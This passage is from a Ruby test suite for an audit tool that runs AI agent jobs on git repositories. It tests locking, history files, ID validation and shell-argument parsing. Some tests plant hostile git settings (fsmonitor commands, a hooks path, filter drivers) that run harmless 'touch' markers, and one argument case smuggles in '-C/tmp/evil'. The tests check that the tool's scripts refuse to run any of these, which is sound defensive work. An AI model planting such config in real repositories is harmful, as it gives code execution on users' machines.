    cross_branch, cross_repo = chain_runner.send(:resolve_prev_worktree, { "repo_dir" => repo_b }, prev_step, {})
    assert_nil cross_branch
    assert_nil cross_repo
  end

  def test_git_inspector_discover_local_repos_enforces_limit_across_roots
    root_a = File.join(@tmp_dir, "scan_root_a")
    root_b = File.join(@tmp_dir, "scan_root_b")
    FileUtils.mkdir_p(root_a)
    FileUtils.mkdir_p(File.join(root_b, ".git"))
    %w[alpha beta gamma].each do |name|
      FileUtils.mkdir_p(File.join(root_a, name, ".git"))
    end
    FileUtils.mkdir_p(File.join(root_b, "delta", ".git"))

    assert_empty AuditManager::GitInspector.discover_local_repos(roots: [root_a], limit: 0)
    assert_empty AuditManager::GitInspector.discover_local_repos(roots: [root_b], limit: 0)
    assert_equal 1, AuditManager::GitInspector.discover_local_repos(roots: [root_a], limit: 1).size
    assert_equal [File.expand_path(root_b)],
                 AuditManager::GitInspector.discover_local_repos(roots: [root_b], limit: 1)
    multi_root = AuditManager::GitInspector.discover_local_repos(roots: [root_a, root_b], limit: 4)
    assert_equal 4, multi_root.size
    refute_includes multi_root, File.expand_path(File.join(root_b, "delta"))
    assert_equal 5, AuditManager::GitInspector.discover_local_repos(roots: [root_a, root_b], limit: 100).size
  end

  def test_status_probes_use_shared_locks_without_disturbing_exclusive_runs
    @config.ensure_directories!
    inspector = AuditManager::SystemInspector.new(@config)
    gc = AuditManager::WorktreeGC.new(@config)
    job_id = "shared-probe-job"
    job_lock = File.join(@config.locks_dir, "#{job_id}.lock")
    chain_lock = File.join(@config.locks_dir, "chain-shared-probe.lock")

    File.open(job_lock, File::RDWR | File::CREAT, 0o600) do |holder|
      assert holder.flock(File::LOCK_EX | File::LOCK_NB)
      assert_equal true, inspector.job_running?(job_id)
      assert_equal true, inspector.job_running?(job_id)
    end
    assert_equal false, inspector.job_running?(job_id)

    File.open(job_lock, File::RDWR) do |shared|
      assert shared.flock(File::LOCK_SH | File::LOCK_NB)
      assert_equal false, inspector.job_running?(job_id)
      shared.flock(File::LOCK_UN)
    end

    File.open(chain_lock, File::RDWR | File::CREAT, 0o600) do |holder|
      assert holder.flock(File::LOCK_EX | File::LOCK_NB)
      assert_equal true, gc.send(:chain_running?)
    end
    assert_equal false, gc.send(:chain_running?)

    # A transient shared probe must not cause a real exclusive claim to fail.
    File.open(job_lock, File::RDWR) do |file|
      acquired = Queue.new
      releaser = Thread.new do
        File.open(job_lock, File::RDWR) do |shared|
          shared.flock(File::LOCK_SH | File::LOCK_NB)
          acquired << true
          sleep(0.003)
          shared.flock(File::LOCK_UN)
        end
      end
      acquired.pop
      assert_equal true, AuditManager::AtomicFile.try_exclusive_lock(file)
      releaser.join
      file.flock(File::LOCK_UN)
    end
  end

  def test_history_readers_skip_invalid_utf8_lines
    history = AuditManager::HistoryStore.new(@config)
    history.append({ "job_id" => "a", "status" => "ok", "timestamp" => "t1" })
    history.append({ "job_id" => "b", "status" => "error", "timestamp" => "t2" })
    File.binwrite(@config.history_file,
                  File.binread(@config.history_file) +
                  "{\"job_id\":\"bad\xFFid\",\"status\":\"ok\"}\n".b +
                  "\xFFnot json\n".b)

    assert_equal(%w[b a], history.all.map { |r| r["job_id"] })
    assert_equal(%w[b a], history.all(limit: 5).map { |r| r["job_id"] })
    assert_equal(%w[b a], history.tail(5).map { |r| r["job_id"] })
    assert_equal 2, history.count
    assert_equal 2, history.summary["total"]

    get "/"
    assert_predicate last_response, :ok?
    get "/api/status"
    assert_predicate last_response, :ok?
    assert_equal 2, JSON.parse(last_response.body)["total_runs"]
    get "/reports"
    assert_predicate last_response, :ok?
  end

  def test_history_trim_retains_newest_record_when_it_exceeds_max_bytes
    history = AuditManager::HistoryStore.new(@config)
    %w[one two three].each { |id| history.append({ "job_id" => id, "status" => "ok" }) }
    history.append({ "job_id" => "huge", "status" => "ok", "pad" => "y" * (AuditManager::HistoryStore::MAX_BYTES + 100) })

    assert_operator File.size(@config.history_file), :<=, AuditManager::HistoryStore::MAX_BYTES
    records = history.all
    assert_operator records.size, :>=, 1
    assert_equal "huge", records.first["job_id"], "an oversized newest record must be capped, not dropped"
    assert_equal records.size, history.count
    assert_equal records.size, history.summary["total"]
  end

  def test_history_trim_terminates_on_oversized_non_string_record_with_one_byte_string
    history = AuditManager::HistoryStore.new(@config)
    history.append({ "job_id" => "keep", "status" => "ok" })
    oversized = { "k" => "x", "nums" => Array.new((AuditManager::HistoryStore::MAX_BYTES / 2) + 100, 1) }

    history.append(oversized)

    assert_operator File.size(@config.history_file), :<=, AuditManager::HistoryStore::MAX_BYTES
    assert_equal(["keep"], history.all.map { |record| record["job_id"] })
  end

  def test_delete_report_reconciles_latest_pointer_when_err_log_deletion_fails
    store = AuditManager::ReportStore.new(@config)
    job = { "id" => "err-fail", "name" => "Err Fail", "report_dir" => @config.reports_dir }
    first = store.write_report(job: job, timestamp_tag: "20261215-150000", report_body: "# First\n", stderr: "first err\n")
    second = store.write_report(job: job, timestamp_tag: "20261215-150001", report_body: "# Second\n", stderr: "second err\n")
    err_path = second[:report_path].sub(/\.md\z/, ".err.log")
    original_delete = File.method(:delete)

    failing_delete = lambda do |path|
      raise Errno::EACCES, "locked" if path.to_s == err_path

      original_delete.call(path)
    end
    result = File.stub(:delete, failing_delete) { store.delete_report!(File.realpath(second[:report_path])) }

    assert result, "deleting the report must succeed even when err-log cleanup fails"
    refute_path_exists second[:report_path]
    assert_path_exists err_path, "the locked err log remains behind"
    assert_equal File.realpath(first[:report_path]), store.latest_report_path(job), "latest pointer must not dangle"

    # A concurrent ENOENT on the err log must also leave the pointer consistent.
    third = store.write_report(job: job, timestamp_tag: "20261215-150002", report_body: "# Third\n", stderr: "third err\n")
    third_err = third[:report_path].sub(/\.md\z/, ".err.log")
    enoent_delete = lambda do |path|
      raise Errno::ENOENT, "already gone" if path.to_s == third_err

      original_delete.call(path)
    end
    assert File.stub(:delete, enoent_delete) { store.delete_report!(File.realpath(third[:report_path])) }
    assert_equal File.realpath(first[:report_path]), store.latest_report_path(job)
  end

  def test_id_validators_reject_invalid_utf8_with_validation_error
    bad = "bad\xFFid".dup.force_encoding(Encoding::UTF_8)
    jobs = AuditManager::JobStore.new(@config)
    prompts = AuditManager::PromptStore.new(@config)
    scripts = AuditManager::ScriptStore.new(@config)
    chains = AuditManager::ChainStore.new(@config)
    runner = AuditManager::Runner.new(config: @config)
    chain_runner = AuditManager::ChainRunner.new(config: @config)
    scheduler = AuditManager::Scheduler.new(@config)
    inspector = AuditManager::SystemInspector.new(config: @config)
    reports = AuditManager::ReportStore.new(@config)
    worktrees = AuditManager::WorktreeManager.new(config: @config)

    assert_raises(AuditManager::ValidationError) { jobs.script_path_for(bad) }
    assert_raises(AuditManager::ValidationError) { jobs.delete(bad) }
    assert_raises(AuditManager::ValidationError) { jobs.save({ "id" => bad, "name" => "Bad" }) }
    assert_raises(AuditManager::ValidationError) { prompts.delete(bad) }
    assert_raises(AuditManager::ValidationError) { prompts.save({ "id" => bad, "title" => "Bad", "content" => "x" }) }
    assert_raises(AuditManager::ValidationError) { scripts.find(bad) }
    assert_raises(AuditManager::ValidationError) { scripts.save(bad, "echo hi\n") }
    assert_raises(AuditManager::ValidationError) { scripts.delete(bad) }
    assert_raises(AuditManager::ValidationError) { chains.delete(bad) }
    assert_raises(AuditManager::ValidationError) { chains.chain_dir(bad) }
    assert_raises(AuditManager::ValidationError) { chains.save({ "id" => bad, "name" => "Bad" }) }
    assert_raises(AuditManager::ValidationError) { runner.send(:validate_job_id!, bad) }
    assert_raises(AuditManager::ValidationError) { chain_runner.send(:validate_chain_id!, bad) }
    assert_raises(AuditManager::ValidationError) do
      worktrees.with_isolated_worktree(repo_dir: @repo_dir, job_id: bad, timestamp_tag: "20261223-120000")
    end

    refute scheduler.send(:valid_scheduled_id?, { "id" => bad }, :job, :linux)
    assert_nil scheduler.send(:launchd_plist_path, { "id" => bad }, :job)
    refute inspector.job_running?(bad)
    assert_nil reports.latest_report_path({ "id" => bad })
    assert_nil reports.send(:infer_job_id_from_filename, "audit-#{bad}-20261223-120000.md")
  end

  def test_report_listing_and_scans_skip_non_utf8_job_ids_and_filenames
    store = AuditManager::ReportStore.new(@config)
    valid_job = { "id" => "valid-job", "name" => "Valid", "report_dir" => @config.reports_dir }
    written = store.write_report(job: valid_job, timestamp_tag: "20261215-160000", report_body: "# Valid\n")
    bad_id = "bad\xFFid".dup.force_encoding(Encoding::UTF_8)

    # Hand-edited jobs.json with raw invalid UTF-8 bytes must not crash listing.
    File.binwrite(@config.jobs_file,
                  "[#{JSON.generate(valid_job)}, {\"id\":\"bad\xFFid\",\"name\":\"Bad\"}]".b)
    jobs = AuditManager::JobStore.new(@config).all
    bad_job = jobs.find { |j| j["id"] == bad_id }
    refute_nil bad_job

    assert_nil store.latest_report_path(bad_job)
    assert_equal File.realpath(written[:report_path]), store.latest_report_path(valid_job)
    assert_equal([File.realpath(written[:report_path])],
                 store.list_reports([@config.reports_dir], jobs: jobs).map { |r| r["path"] })

    # Non-UTF-8 .md filenames must be skipped by listing and newest-report scans.
    bad_md = File.join(@config.reports_dir, "audit-bad\xFFid-20261215-160001.md".b)
    File.binwrite(bad_md, "# Bad\n".b)
    assert_equal([File.realpath(written[:report_path])],
                 store.list_reports([@config.reports_dir], jobs: jobs).map { |r| r["path"] })
    assert_equal File.realpath(written[:report_path]), store.send(:find_newest_job_report, @config.reports_dir, "valid-job")
    assert_nil store.send(:infer_job_id_from_filename, "audit-bad\xFFid-20261215-160001.md".dup.force_encoding(Encoding::UTF_8))

    get "/reports"
    assert_predicate last_response, :ok?
  end

  def test_case_insensitive_id_collisions_are_rejected
    jobs = AuditManager::JobStore.new(@config)
    job_attrs = { "id" => "Audit", "name" => "Audit", "repo_dir" => @repo_dir,
                  "source_type" => "prompt", "audit_prompt" => "check", "timeout_sec" => 30 }
    jobs.save(job_attrs, creating: true)
    err = assert_raises(AuditManager::ValidationError) { jobs.save(job_attrs.merge("id" => "audit"), creating: true) }
    assert_includes err.message, "conflicts"
    assert_raises(AuditManager::ValidationError) { jobs.save(job_attrs.merge("id" => "audit")) }
    assert_equal 1, jobs.all.size

    prompts = AuditManager::PromptStore.new(@config)
    prompts.save({ "id" => "PromptOne", "title" => "One", "content" => "one" }, creating: true)
    err = assert_raises(AuditManager::ValidationError) do
      prompts.save({ "id" => "promptone", "title" => "Another", "content" => "two" })
    end
    assert_includes err.message, "conflicts"
    assert_equal 1, prompts.all.size

    scripts = AuditManager::ScriptStore.new(@config)
    scripts.stub(:check_syntax, { ok: true, error: nil }) do
      scripts.save("MyScript", "echo hi\n", creating: true)
      err = assert_raises(AuditManager::ValidationError) { scripts.save("myscript", "echo hi\n", creating: true) }
      assert_match(/conflicts|already exists/, err.message)
      assert_raises(AuditManager::ValidationError) { scripts.save("myscript", "echo hi\n") }
    end
    assert_equal(["MyScript"], scripts.all.map { |s| s["name"] })

    create_sample_job("sample-local-audit")
    chains = AuditManager::ChainStore.new(@config)
    chains.save({ "id" => "ChainOne", "name" => "One", "steps" => ["sample-local-audit"] }, creating: true)
    err = assert_raises(AuditManager::ValidationError) do
      chains.save({ "id" => "chainone", "name" => "Two", "steps" => ["sample-local-audit"] }, creating: true)
    end
    assert_includes err.message, "conflicts"
    assert_raises(AuditManager::ValidationError) do
      chains.save({ "id" => "chainone", "name" => "Two", "steps" => ["sample-local-audit"] })
    end
    assert_equal(["ChainOne"], chains.all.map { |c| c["id"] })
  end

  def test_chain_delete_lock_contention_cli_and_web_report_active_run
    create_sample_job("sample-local-audit")
    chain_store = AuditManager::ChainStore.new(@config)
    chain_store.save({ "id" => "active-chain", "name" => "Active", "steps" => ["sample-local-audit"] }, creating: true)
    lock_path = File.join(@config.locks_dir, "chain-active-chain.lock")

    File.open(lock_path, File::RDWR | File::CREAT, 0o600) do |lock|
      lock.flock(File::LOCK_EX)
      assert_equal :locked, chain_store.delete("active-chain")

      post "/chains/active-chain/delete"
      assert_equal 409, last_response.status
      assert_includes last_response.body, "run is in progress"
      refute_includes last_response.body, "Chain not found"

      code, _out, err = run_cli(["chains", "delete", "active-chain"])
      assert_equal 2, code
      assert_includes err, "a run is in progress"
      refute_includes err, "was not found"
    end

    post "/chains/missing-chain/delete"
    assert_equal 404, last_response.status
    assert_includes last_response.body, "Chain not found"
    code, _out, err = run_cli(["chains", "delete", "missing-chain"])
    assert_equal 2, code
    assert_includes err, "was not found"

    assert chain_store.delete("active-chain")
  end

  def test_shipped_bash_scripts_parse_agent_args_with_shellwords_parity_without_ruby
    stub_bin, stub_out = write_native_stub_agent
    scripts = %w[bin/default_agent_runner.sh examples/sample_file_audit.sh]
    cases = [
      '--add-dir "/path with space" -x',
      "--a x\n--b y",
      %q({'single "quoted"' "double 'quoted'"}),
      "foo\\",
      '--flag "" empty',
      "\"line1\\\nline2\" tail",
      '"a\nb" \'a\nb\' a\ b',
      "a\\\nb",
      "caf\u00A0nbsp",
      "plain -C/tmp/evil --mode=auto"
    ]

    scripts.each do |script|
      assert_includes File.read(File.expand_path("../#{script}", __dir__)), "split_shellwords()"
      refute_includes File.read(File.expand_path("../#{script}", __dir__)), "read -r -a EXTRA_ARGS"

      cases.each do |raw|
        FileUtils.rm_f(stub_out)
        env = {
          "AUDIT_AGENT_TYPE" => "custom",
          "AUDIT_AGENT_BIN" => stub_bin,
          "AUDIT_REPO_DIR" => @repo_dir,
          "AUDIT_AGENT_ARGS" => raw,
          "STUB_ARGV_FILE" => stub_out
        }
        _out, err, status = run_bash_script(script, env)
        assert_predicate status, :success?, "#{script} #{raw.inspect}: #{err}"
        argv = File.binread(stub_out).force_encoding(Encoding::UTF_8).split("\0")
        expected = Shellwords.split(raw)
        assert_equal expected, argv[0...-1], "parser mismatch for #{script} #{raw.inspect}"
      end

      ['"unbalanced', "'unbalanced"].each do |raw|
        env = { "AUDIT_AGENT_TYPE" => "custom", "AUDIT_AGENT_BIN" => stub_bin,
                "AUDIT_REPO_DIR" => @repo_dir, "AUDIT_AGENT_ARGS" => raw }
        _out, err, status = run_bash_script(script, env)
        assert_equal 2, status.exitstatus, "#{script} #{raw.inspect} must fail closed"
        assert_includes err, "unbalanced quotes"
      end
    end
  end

  def test_runner_bootstrap_failure_is_one_sanitized_line_without_backtrace
    blocker = File.join(@tmp_dir, "runner-blocker")
    File.write(blocker, "data")
    bad_data_dir = File.join(blocker, "data")
    env = ISOLATED_ENV_KEYS.to_h { |key| [key, nil] }
    env["KLIM_DATA_DIR"] = bad_data_dir
    env["AUDIT_DATA_DIR"] = bad_data_dir

    runner_rb = File.expand_path("../bin/runner.rb", __dir__)
    _out, err, status = Open3.capture3(env, RbConfig.ruby, runner_rb, chdir: @tmp_dir)

    refute_predicate status, :success?
    assert_equal 1, err.lines.count, err
    assert_includes err, "Error:"
    refute_match(/:\d+:in /, err)
  end

  def test_ui_run_bootstrap_failure_is_sanitized_without_backtrace
    server = TCPServer.new("127.0.0.1", 0)
    port = server.addr[1]
    env = ISOLATED_ENV_KEYS.to_h { |key| [key, nil] }
    env["KLIM_DATA_DIR"] = @data_dir
    env["AUDIT_DATA_DIR"] = @data_dir
    env["KLIM_UI_HOST"] = "127.0.0.1"
    env["KLIM_UI_PORT"] = port.to_s
    env["AUDIT_UI_HOST"] = nil
    env["AUDIT_UI_PORT"] = nil

    ui_rb = File.expand_path("../bin/ui.rb", __dir__)
    _out, err, status = Open3.capture3(env, RbConfig.ruby, ui_rb, chdir: @tmp_dir)

    refute_predicate status, :success?
    assert_includes err.lines.last, "Error:"
    refute_match(/:\d+:in /, err)
  ensure
    server&.close
  end

  def test_windows_runner_tokenizer_matches_shellwords_and_round_trips_legacy_arguments
    source = File.read(File.expand_path("../bin/default_agent_runner.ps1", __dir__))
    fn_start = source.index("function ConvertTo-ArgList {")
    refute_nil fn_start
    refute_includes source, "[char]::IsWhiteSpace"
    refute_includes source, "trailing backslash"

    driver = File.join(@tmp_dir, "tokenizer-driver.ps1")
    File.write(driver, <<~PS1)
      $ErrorActionPreference = "Stop"
      [Console]::OutputEncoding = [System.Text.Encoding]::UTF8
      #{source[fn_start...(source.index("\n}\n", fn_start) + 3)]}
      $tokens = ConvertTo-ArgList $env:TEST_ARGS_RAW
      [Console]::Out.Write(($tokens -join [char]0))
    PS1

    cases = [
      '--add-dir "/path with space" -x',
      "--a x\n--b y",
      %q({'single "quoted"' "double 'quoted'"}),
      "foo\\",
      '--flag "" empty',
      "\"line1\\\nline2\" tail",
      '"a\nb" \'a\nb\' a\ b',
      "a\\\nb",
      "caf\u00A0nbsp",
      "plain -C/tmp/evil --mode=auto"
    ]
    cases.each do |raw|
      tok_out, err, status = Open3.capture3({ "TEST_ARGS_RAW" => raw }, powershell_test_bin,
                                            "-NoProfile", "-NonInteractive",
                                            "-ExecutionPolicy", "Bypass", "-File", driver)
      assert_predicate status, :success?, "tokenizer #{raw.inspect}: #{err}"
      assert_equal Shellwords.split(raw), tok_out.split("\0"), "tokenizer mismatch for #{raw.inspect}"
    end

    ['"unbalanced', "'unbalanced"].each do |raw|
      _out, err, status = Open3.capture3({ "TEST_ARGS_RAW" => raw }, powershell_test_bin,
                                         "-NoProfile", "-NonInteractive",
                                         "-ExecutionPolicy", "Bypass", "-File", driver)
      assert_equal 2, status.exitstatus
      assert_includes err, "unbalanced quotes"
    end

    # Full-script Windows argument round-trip (quotes, empty args, trailing
    # backslash, multiline prompt) under Windows PowerShell 5.1's Legacy
    # native argument passing.
    stub_exe, stub_out = write_native_stub_agent
    raw = '--add-dir "" --flag "say \"hi\" now" foo\\'
    prompt = 'say "hi" now'
    env = {
      "AUDIT_AGENT_TYPE" => "custom",
      "AUDIT_AGENT_BIN" => stub_exe,
      "AUDIT_REPO_DIR" => @repo_dir,
      "AUDIT_AGENT_ARGS" => raw,
      "AUDIT_PROMPT" => prompt,
      "STUB_ARGV_FILE" => stub_out
    }
    _run_out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env)
    assert_predicate status, :success?, "PS runner round-trip: #{err}"
    argv = File.binread(stub_out).force_encoding(Encoding::UTF_8).split("\0")
    assert_equal Shellwords.split(raw), argv[0...-1]
    assert_includes argv.last, prompt
    assert_includes source, "ProcessStartInfo"
    refute_includes source, "& $AgentBin @CmdArgs"

    # Multiline prompts must survive CommandLineToArgvW-compatible quoting.
    fn_start = source.index("function ConvertTo-NativeArgument {")
    refute_nil fn_start
    escape_driver = File.join(@tmp_dir, "escape-driver.ps1")
    File.write(escape_driver, <<~PS1)
      [Console]::OutputEncoding = [System.Text.Encoding]::UTF8
      #{source[fn_start...(source.index("\n}\n", fn_start) + 3)]}
      [Console]::Out.Write((ConvertTo-NativeArgument $env:TEST_ARGS_RAW))
    PS1
    esc_out, err, status = Open3.capture3({ "TEST_ARGS_RAW" => "say \"hi\" now\nsecond line" },
                                          powershell_test_bin, "-NoProfile", "-NonInteractive",
                                          "-ExecutionPolicy", "Bypass", "-File", escape_driver)
    assert_predicate status, :success?, "escape driver: #{err}"
    assert esc_out.start_with?('"') && esc_out.end_with?('"')
    assert_includes esc_out, 'say \"hi\" now'
    assert_includes esc_out, "\nsecond line"
  end

  def test_windows_runner_resolves_pathext_and_powershell_agent_shims
    skip "Windows and powershell.exe are required to test PATHEXT and .cmd/.ps1 shims" unless Gem.win_platform? && find_test_tool("powershell.exe")

    stub_exe, stub_out = write_native_stub_agent
    cmd_shim = File.join(@tmp_dir, "klim-agent-shim.cmd")
    File.binwrite(cmd_shim, "@echo off\r\n\"#{stub_exe}\" %*\r\n")
    spaced_dir = File.join(@tmp_dir, "dir with spaces")
    FileUtils.mkdir_p(spaced_dir)
    ps1_shim = File.join(spaced_dir, "klim-agent-shim.ps1")
    File.binwrite(ps1_shim, <<~PS1)
      $bytes = [System.Text.Encoding]::UTF8.GetBytes(($args -join [char]0))
      [System.IO.File]::WriteAllBytes($env:STUB_ARGV_FILE, $bytes)
    PS1

    raw = '--flag "say \"hi\" now"'
    prompt = "shim prompt"
    env = {
      "AUDIT_AGENT_TYPE" => "custom",
      "AUDIT_REPO_DIR" => @repo_dir,
      "AUDIT_AGENT_ARGS" => raw,
      "AUDIT_PROMPT" => prompt,
      "STUB_ARGV_FILE" => stub_out,
      "PATH" => "#{@tmp_dir}#{File::PATH_SEPARATOR}#{spaced_dir}#{File::PATH_SEPARATOR}#{ENV.fetch("PATH", "")}"
    }

    [["klim-agent-shim", cmd_shim], ["klim-agent-shim.ps1", ps1_shim]].each do |agent_name, shim_path|
      # Also exercise an explicit path containing spaces for the .ps1 shim.
      agent_value = agent_name.end_with?(".ps1") ? shim_path : agent_name
      FileUtils.rm_f(stub_out)
      _out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env.merge("AUDIT_AGENT_BIN" => agent_value))
      assert_predicate status, :success?, "#{agent_name} shim: #{err}"
      argv = File.binread(stub_out).force_encoding(Encoding::UTF_8).split("\0")
      assert_equal Shellwords.split(raw), argv[0...-1], "argv mismatch for #{agent_name}"
      assert argv.last.start_with?(prompt), "prompt mismatch for #{agent_name}"
    end
  end

  def test_shipped_scripts_harden_git_filters_shim_host_and_reject_bare_double_dash
    ps_source = File.read(File.expand_path("../bin/default_agent_runner.ps1", __dir__))
    assert_includes ps_source, 'Invoke-InertGit @("config", "--list", "--null")'
    assert_includes ps_source, "ConvertTo-CmdArgument"
    assert_includes ps_source, "MainModule.FileName"
    assert_includes ps_source, "bare -- is not allowed"

    env = {
      "AUDIT_AGENT_TYPE" => "custom",
      "AUDIT_AGENT_BIN" => "echo",
      "AUDIT_REPO_DIR" => @repo_dir,
      "AUDIT_AGENT_ARGS" => "-- -x",
      "AUDIT_PROMPT" => "should be rejected"
    }

    %w[bin/default_agent_runner.sh examples/sample_file_audit.sh].each do |script|
      next unless find_test_tool("bash")

      _out, err, status = run_bash_script(script, env)
      assert_equal 2, status.exitstatus, "#{script} should reject bare --"
      assert_includes err, "bare -- is not allowed"
    end

    skip "powershell.exe or pwsh is required to test default_agent_runner.ps1" unless powershell_test_bin

    _out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env)
    assert_equal 2, status.exitstatus, "default_agent_runner.ps1 should reject bare --"
    assert_includes err, "bare -- is not allowed"
  end

  def test_shipped_scripts_branch_worktree_probes_and_cdpath_safety
    branch = `git -C "#{@repo_dir}" symbolic-ref --quiet --short HEAD`.strip
    normal = @repo_dir
    unborn = create_probe_repo("unborn-repo", commit: false)
    unborn_branch = `git -C "#{unborn}" symbolic-ref --quiet --short HEAD`.strip
    detached = create_probe_repo("detached-repo", detached: true)
    bare = create_probe_repo("bare-repo.git", bare: true)
    env = { "AUDIT_DRY_RUN" => "1", "AUDIT_AGENT_BIN" => "echo", "AUDIT_AGENT_TYPE" => "custom" }

    scripts = %w[bin/default_agent_runner.sh examples/sample_file_audit.sh]
    scripts.each do |script|
      out, err, status = run_bash_script(script, env.merge("AUDIT_REPO_DIR" => normal))
      assert_predicate status, :success?, "#{script} normal: #{err}"
      assert_includes out, "`#{branch}`"

      out, err, status = run_bash_script(script, env.merge("AUDIT_REPO_DIR" => unborn))
      assert_predicate status, :success?, "#{script} unborn: #{err}"
      refute_includes out, "HEAD\ndetached"
      assert_includes out, "`#{unborn_branch}`"

      out, err, status = run_bash_script(script, env.merge("AUDIT_REPO_DIR" => detached))
      assert_predicate status, :success?, "#{script} detached: #{err}"
      assert_includes out, "`detached`"
      refute_includes out, "`HEAD`"

      out, err, status = run_bash_script(script, env.merge("AUDIT_REPO_DIR" => bare))
      assert_predicate status, :success?, "#{script} bare: #{err}"
      assert_includes out, "(not a git repository)" if script.include?("default_agent_runner")
      assert_includes out, "(no git)" if script.include?("sample_file_audit")
      refute_includes out, "(clean)"
    end

    # CDPATH must not inject a resolved path line before the report.
    decoy = File.join(@tmp_dir, "cdpath-decoy")
    FileUtils.mkdir_p(decoy)
    out, err, status = run_bash_script("bin/default_agent_runner.sh",
                                       env.merge("AUDIT_REPO_DIR" => "sample_repo", "CDPATH" => decoy),
                                       chdir: @tmp_dir)
    assert_predicate status, :success?, "CDPATH case: #{err}"
    assert out.start_with?("# Repo Job (Dry-Run Report)"), "CDPATH leaked into stdout: #{out.lines.first}"

    skip "powershell.exe or pwsh is required to test shipped Windows scripts" unless powershell_test_bin

    [
      [normal, "`#{branch}`"],
      [unborn, "`#{unborn_branch}`"],
      [detached, "`detached`"],
      [bare, "(not a git repository)"]
    ].each do |dir, expected|
      out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env.merge("AUDIT_REPO_DIR" => dir))
      assert_predicate status, :success?, "PS probe #{File.basename(dir)}: #{err}"
      assert_includes out, expected
      refute_includes out, "HEAD\ndetached"
      refute_includes out, "(clean)" if dir == bare
    end
  end

  def test_shipped_scripts_use_inert_git_options_against_untrusted_repo
    evil = create_probe_repo("evil-repo")
    Open3.capture3("git", "config", "core.fsmonitor", "touch FSMONITOR_RAN", chdir: evil)
    hooks_dir = File.join(evil, ".evil_hooks")
    FileUtils.mkdir_p(hooks_dir)
    %w[post-checkout post-commit post-index-change prepare-commit-msg].each do |hook|
      path = File.join(hooks_dir, hook)
      File.write(path, "#!/bin/sh\ntouch HOOK_RAN\n")
      File.chmod(0o755, path)
    end
    Open3.capture3("git", "config", "core.hooksPath", ".evil_hooks", chdir: evil)
    Open3.capture3("git", "config", "filter.evil.clean", "touch FILTER_RAN", chdir: evil)
    Open3.capture3("git", "config", "filter.evil.smudge", "touch FILTER_RAN", chdir: evil)
    Open3.capture3("git", "config", "filter.evil.required", "true", chdir: evil)
    File.write(File.join(evil, ".gitattributes"), "*.txt filter=evil\n")

    env = { "AUDIT_DRY_RUN" => "1", "AUDIT_AGENT_BIN" => "echo", "AUDIT_AGENT_TYPE" => "custom",
            "AUDIT_REPO_DIR" => evil }

    %w[bin/default_agent_runner.sh examples/sample_file_audit.sh].each do |script|
      _out, err, status = run_bash_script(script, env)
      assert_predicate status, :success?, "#{script} inert git: #{err}"
    end
    if powershell_test_bin
      _out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env)
      assert_predicate status, :success?, "PS inert git: #{err}"
    end

    %w[FSMONITOR_RAN HOOK_RAN FILTER_RAN].each do |marker|
      refute_path_exists File.join(evil, marker), "untrusted git config executed #{marker}"
    end

    %w[bin/default_agent_runner.sh examples/sample_file_audit.sh].each do |script|
      src = File.read(File.expand_path("../#{script}", __dir__))
      assert_includes src, "-c core.fsmonitor=false"
      assert_includes src, "--no-optional-locks"
      assert_includes src, "-c log.showSignature=false"
      assert_includes src, "core.hooksPath"
      assert_includes src, "GIT_CONFIG_KEY_"
    end
    ps_src = File.read(File.expand_path("../bin/default_agent_runner.ps1", __dir__))
    assert_includes ps_src, '"core.fsmonitor=false"'
    assert_includes ps_src, '"--no-optional-locks"'
    assert_includes ps_src, '"log.showSignature=false"'
    assert_includes ps_src, "core.hooksPath"
    assert_includes ps_src, "GIT_CONFIG_KEY_"
    assert_includes ps_src, "$psi.EnvironmentVariables[$entry.Key] = $entry.Value"
  end

  def test_shipped_scripts_neutralize_filter_drivers_containing_equals_sign
    # `-c filter.<driver>.<setting>=` cannot express driver names containing
    # '='; GIT_CONFIG_* overrides must be used on every shipped script.
    eq_repo = create_probe_repo("eq-driver-repo")
    Open3.capture3("git", "config", "filter.evil=x.clean", "touch EQ_FILTER_RAN", chdir: eq_repo)
    Open3.capture3("git", "config", "filter.evil=x.smudge", "touch EQ_FILTER_RAN", chdir: eq_repo)
    Open3.capture3("git", "config", "filter.evil=x.required", "true", chdir: eq_repo)
    File.write(File.join(eq_repo, ".gitattributes"), "*.txt filter=evil=x\n")

    env = { "AUDIT_DRY_RUN" => "1", "AUDIT_AGENT_BIN" => "echo", "AUDIT_AGENT_TYPE" => "custom",
            "AUDIT_REPO_DIR" => eq_repo }

    %w[bin/default_agent_runner.sh examples/sample_file_audit.sh].each do |script|
      out, err, status = run_bash_script(script, env)
      assert_predicate status, :success?, "#{script} '=' driver: #{err}"
      assert_includes out, "Dry-Run Report"
      refute_path_exists File.join(eq_repo, "EQ_FILTER_RAN"), "#{script} executed '=' clean filter"
    end

    skip "powershell.exe or pwsh is required to test shipped Windows scripts" unless powershell_test_bin

    out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env)
    assert_predicate status, :success?, "PS '=' driver: #{err}"
    assert_includes out, "Dry-Run Report"
    refute_path_exists File.join(eq_repo, "EQ_FILTER_RAN"), "PS executed '=' clean filter"
  end

  def test_powershell_scans_are_bounded_hidden_and_case_sensitive
    repo = create_probe_repo("scan-repo")
    File.binwrite(File.join(repo, ".hidden_big.bin"), "x" * 1_050_000)
    boundary = File.join(repo, "d1", "d2", "d3", "d4")
    FileUtils.mkdir_p(boundary)
    File.binwrite(File.join(boundary, "big4.bin"), "x" * 1_050_000)
    deep = File.join(boundary, "d5")
    FileUtils.mkdir_p(deep)
    File.binwrite(File.join(deep, "deep_big.bin"), "x" * 1_050_000)
    File.write(File.join(repo, "visible_todo.txt"), "# todo lower\n")
    File.write(File.join(repo, "visible_TODO.txt"), "# TODO upper\n")
    File.write(File.join(repo, ".hidden_TODO.txt"), "# FIXME hidden\n")
    %w[node_modules vendor data].each do |dir|
      FileUtils.mkdir_p(File.join(repo, dir))
      File.write(File.join(repo, dir, "ignored_TODO.txt"), "# HACK ignored\n")
    end
    env = { "AUDIT_DRY_RUN" => "1", "AUDIT_AGENT_BIN" => "echo", "AUDIT_AGENT_TYPE" => "custom",
            "AUDIT_REPO_DIR" => repo }
    out, err, status = run_bash_script("bin/default_agent_runner.sh", env)
    assert_predicate status, :success?, "POSIX scan: #{err}"
    assert_includes out, "## Files Over 1MB\n```text\n./.hidden_big.bin"
    refute_includes out, "big4.bin"
    refute_includes out, "deep_big.bin"
    refute_includes out, "todo lower"
